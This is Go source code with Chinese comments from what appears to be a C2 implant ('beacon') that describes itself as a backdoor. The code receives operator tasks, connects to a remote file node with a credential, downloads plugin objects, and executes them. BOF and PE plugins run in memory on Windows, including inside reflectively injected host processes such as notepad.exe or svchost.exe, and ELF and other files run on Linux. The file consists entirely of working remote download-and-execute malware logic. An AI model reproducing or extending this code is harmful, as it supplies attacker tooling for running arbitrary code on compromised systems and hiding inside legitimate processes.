package main

// 本文件是 0xA8 插件加载的任务分派：解析五段 → 取件 → 按文件类型执行 → 组织回执。
//
// 事实来源：sdk/spec/beacon-development.md §3.3 与 sdk/spec/listener-plugin-loading.md
// §2（五段内容、参数段允许包含 '|'、凭据只用于握手且不回显）。
//
// 纪律：
//   - 第 5 段整段保留（按前 4 个 '|' 切分），不重新拼接；
//   - 凭据只交给 dialFS 作为握手密钥，不进结果正文、不进错误信息；
//   - 未实现的文件类型如实回报「不支持该功能」并给出可读原因，绝不静默丢弃。

import (
	"encoding/base64"
	"fmt"
	"runtime"
	"strings"

	"xuantong/tcpproto"
)

// pluginTask 是 0xA8 五段内容的解析结果。
type pluginTask struct {
	// Addr 是文件节点数据面地址（host:port）。
	Addr string
	// Credential 是一次性拉取凭据（32 位十六进制），只用于握手。
	Credential string
	// FileType 是文件类型：bof / pe / elf / 其它既有类型（大小写不敏感）。
	FileType string
	// Entry 是 BOF/PE 的入口符号或导出名；其它类型是执行方式。
	Entry string
	// Param 是参数段：BOF/PE 为 base64(bof_pack)，其它为原始参数串。
	Param string
}

// 单类型对象上限（与 SDK 的 bof 包同口径）。
const (
	maxBOFObject = 16 << 20
	maxPEImage   = 32 << 20
	maxELFObject = 32 << 20
	maxOtherObj  = 32 << 20
)

// parsePluginTask 按前 4 个 '|' 切分五段内容。
func parsePluginTask(content string) (pluginTask, error) {
	parts := strings.SplitN(content, "|", 5)
	if len(parts) < 5 {
		return pluginTask{}, fmt.Errorf("0xA8 内容段数不足：期望 5 段，实际 %d 段", len(parts))
	}
	t := pluginTask{
		Addr:       strings.TrimSpace(parts[0]),
		Credential: strings.TrimSpace(parts[1]),
		FileType:   strings.ToLower(strings.TrimSpace(parts[2])),
		Entry:      strings.TrimSpace(parts[3]),
		Param:      parts[4],
	}
	if t.Addr == "" {
		return pluginTask{}, fmt.Errorf("0xA8 第 1 段（文件节点地址）为空")
	}
	if _, ok := fsCredentialKey(t.Credential); !ok {
		return pluginTask{}, fmt.Errorf("0xA8 第 2 段（凭据）不是 32 位十六进制")
	}
	if t.FileType == "" {
		return pluginTask{}, fmt.Errorf("0xA8 第 3 段（文件类型）为空")
	}
	return t, nil
}

// executePlugin 执行一条 0xA8 任务并组织回执。
func (b *beacon) executePlugin(task tcpproto.Task) tcpproto.Result {
	pt, err := parsePluginTask(string(task.Content))
	if err != nil {
		return failed(tcpproto.Result{TaskID: task.ID, Token: task.Token, Sleep: uint16(b.sleepSeconds())}, err)
	}
	if reason := pluginTypeUnsupported(pt.FileType); reason != "" {
		return pluginUnsupported(task, b, reason)
	}
	if strings.TrimSpace(b.cfg.FileNode.PluginRoute) == "" {
		return pluginUnsupported(task, b, "本后门未配置插件拉取路由（beacon.json 的 file_node.plugin_route）")
	}

	maxBytes := int64(maxOtherObj)
	switch pt.FileType {
	case "bof":
		maxBytes = maxBOFObject
	case "pe":
		maxBytes = maxPEImage
	case "elf":
		maxBytes = maxELFObject
	}

	client, err := dialFS(pt.Addr, b.cfg.FileNode.PluginRoute, pt.Credential)
	if err != nil {
		return pluginError(task, b, "取件握手失败", err)
	}
	defer client.close()

	obj, err := client.pull(maxBytes)
	if err != nil {
		return pluginError(task, b, "拉取插件对象失败", err)
	}

	header := fmt.Sprintf("插件加载：type=%s entry=%s 对象=%d 字节（%s）",
		pt.FileType, entryOrDefault(pt), len(obj), runtime.GOOS+"/"+runtime.GOARCH)

	// 登记运行中插件（0xAB 治理用）。
	//
	// 登记必须在**开始执行前**完成：长跑插件会一直占着会话位，操作员需要
	// 在它还在跑的时候就能 list 到它、并在需要时 kill 掉。编号随结果一起
	// 回带（见末尾的「（插件编号 #N）」），操作员据此对账。
	entry := b.plugins.Register(pt.FileType, entryOrDefault(pt), task.ID, task.Token, phaseEntry)
	defer b.plugins.Finish(entry)

	out, err := runPluginWithRegistry(entry, pt, obj)
	if entry.outputBytes() > 0 && strings.TrimSpace(out) == "" {
		out = entry.outputText()
	}
	if err != nil {
		res := pluginError(task, b, "执行插件失败", err)
		res.Output = append([]byte(header+"\n"), res.Output...)
		res.Output = append(res.Output, []byte(fmt.Sprintf("\n（插件编号 #%d）", entry.ID))...)
		return res
	}
	res := tcpproto.Result{
		TaskID: task.ID, Token: task.Token, Status: tcpproto.StatusOK,
		Sleep: uint16(b.sleepSeconds()),
	}
	text := header
	if strings.TrimSpace(out) != "" {
		text += "\n--- 输出 ---\n" + out
	}
	text += fmt.Sprintf("\n（插件编号 #%d）", entry.ID)
	res.Output = []byte(truncateOutput(text))
	return res
}

// runPluginWithRegistry 按类型执行插件，并把执行上下文接到登记表上。
//
// 「接上」的三件事：
//   - 输出缓冲：让 list 能报「已收集输出字节数」，并让 kill 终止时能回带
//     终止前已收集的输出（规范 §3.5）；
//   - 终止动作：Windows 入口执行阶段用线程句柄，Linux 子进程用进程组；
//   - 阶段与 PID：Windows 入口执行中为 entry，Linux 子进程为 running。
func runPluginWithRegistry(entry *pluginEntry, pt pluginTask, obj []byte) (string, error) {
	switch pt.FileType {
	case "bof":
		return runBOFPluginRegistered(entry, entryOrDefault(pt), decodeBOFArgs(pt.Param), obj)
	case "pe":
		args := decodeBOFArgs(pt.Param)
		entryName := entryOrDefault(pt)
		// PE 默认走子进程隔离：CRT/TLS/工具链差异导致的访问违例只影响该次任务。
		// 反射/注入实例例外：os.Executable() 指向宿主 exe（notepad.exe /
		// svchost.exe），子进程隔离会把宿主重新拉起来（还可能同 beacon_id 顶号），
		// 因此回退为进程内映射执行，并接入登记表（输出 / 0xAB kill / 单会话位）。
		if peExecutionMode(runningReflected()) == peExecInProcess {
			return runPEPluginRegistered(entry, entryName, args, obj)
		}
		return isolatedPERegistered(entry, obj, entryName, args)
	case "elf":
		return runELFPluginRegistered(entry, obj, pt.Entry, pt.Param)
	default:
		return runExternalPluginRegistered(entry, obj, pt.FileType, pt.Entry, pt.Param)
	}
}

// peExecMode 是 pe（bof-pe）插件的执行方式。
type peExecMode int

const (
	// peExecIsolated 在子进程里执行（独立 exe 的默认路径：崩溃只影响子进程）。
	peExecIsolated peExecMode = iota
	// peExecInProcess 在本进程内执行（反射/注入实例的回退路径）。
	peExecInProcess
)

// peExecutionMode 按是否为反射/注入实例选择 pe 插件的执行方式。
//
// 反射/注入实例里 os.Executable() 返回的是宿主 exe，不能拿来做子进程隔离；
// 独立 exe 仍保留子进程隔离。抽成纯函数便于单测（无需真实 PE 映像）。
func peExecutionMode(reflected bool) peExecMode {
	if reflected {
		return peExecInProcess
	}
	return peExecIsolated
}

// entryOrDefault 返回入口符号（缺省 go，与平台口径一致）。
func entryOrDefault(pt pluginTask) string {
	if pt.Entry != "" {
		return pt.Entry
	}
	return defaultPluginEntry
}

// decodeBOFArgs 解析 base64(bof_pack) 参数；非法时返回 nil（插件会收到空参数）。
func decodeBOFArgs(param string) []byte {
	s := strings.TrimSpace(param)
	if s == "" {
		return nil
	}
	raw, err := base64.StdEncoding.DecodeString(s)
	if err != nil {
		// 容错：去掉可能的换行后再试一次。
		raw, err = base64.StdEncoding.DecodeString(strings.Join(strings.Fields(s), ""))
		if err != nil {
			return nil
		}
	}
	return raw
}

// pluginTypeUnsupported 返回「本平台是否支持该文件类型」的原因（空串表示支持）。
func pluginTypeUnsupported(fileType string) string {
	switch fileType {
	case "bof":
		if runtime.GOOS != "windows" || runtime.GOARCH != "amd64" {
			return "bof 插件只能在 windows/amd64 上内存加载（当前 " + runtime.GOOS + "/" + runtime.GOARCH + "）"
		}
	case "pe":
		if runtime.GOOS != "windows" || runtime.GOARCH != "amd64" {
			return "pe（bof-pe）插件只能在 windows/amd64 上内存加载（当前 " + runtime.GOOS + "/" + runtime.GOARCH + "）"
		}
	case "elf":
		if runtime.GOOS != "linux" {
			return "elf 插件只能在 Linux 上执行（当前 " + runtime.GOOS + "）"
		}
	}
	return ""
}

// pluginUnsupported 构造「不支持该功能」的回执（状态 unsupported）。
func pluginUnsupported(task tcpproto.Task, b *beacon, reason string) tcpproto.Result {
	return tcpproto.Result{
		TaskID: task.ID, Token: task.Token, Status: tcpproto.StatusUnsupported,
		Output: []byte(tcpproto.UnsupportedNotice + "：" + reason),
		Sleep:  uint16(b.sleepSeconds()),
	}
}

// pluginError 构造失败回执。第四参数是阶段说明，错误文本里绝不含凭据。
func pluginError(task tcpproto.Task, b *beacon, stage string, err error) tcpproto.Result {
	return tcpproto.Result{
		TaskID: task.ID, Token: task.Token, Status: tcpproto.StatusError,
		Output: []byte(stage + "：" + err.Error()),
		Sleep:  uint16(b.sleepSeconds()),
	}
}
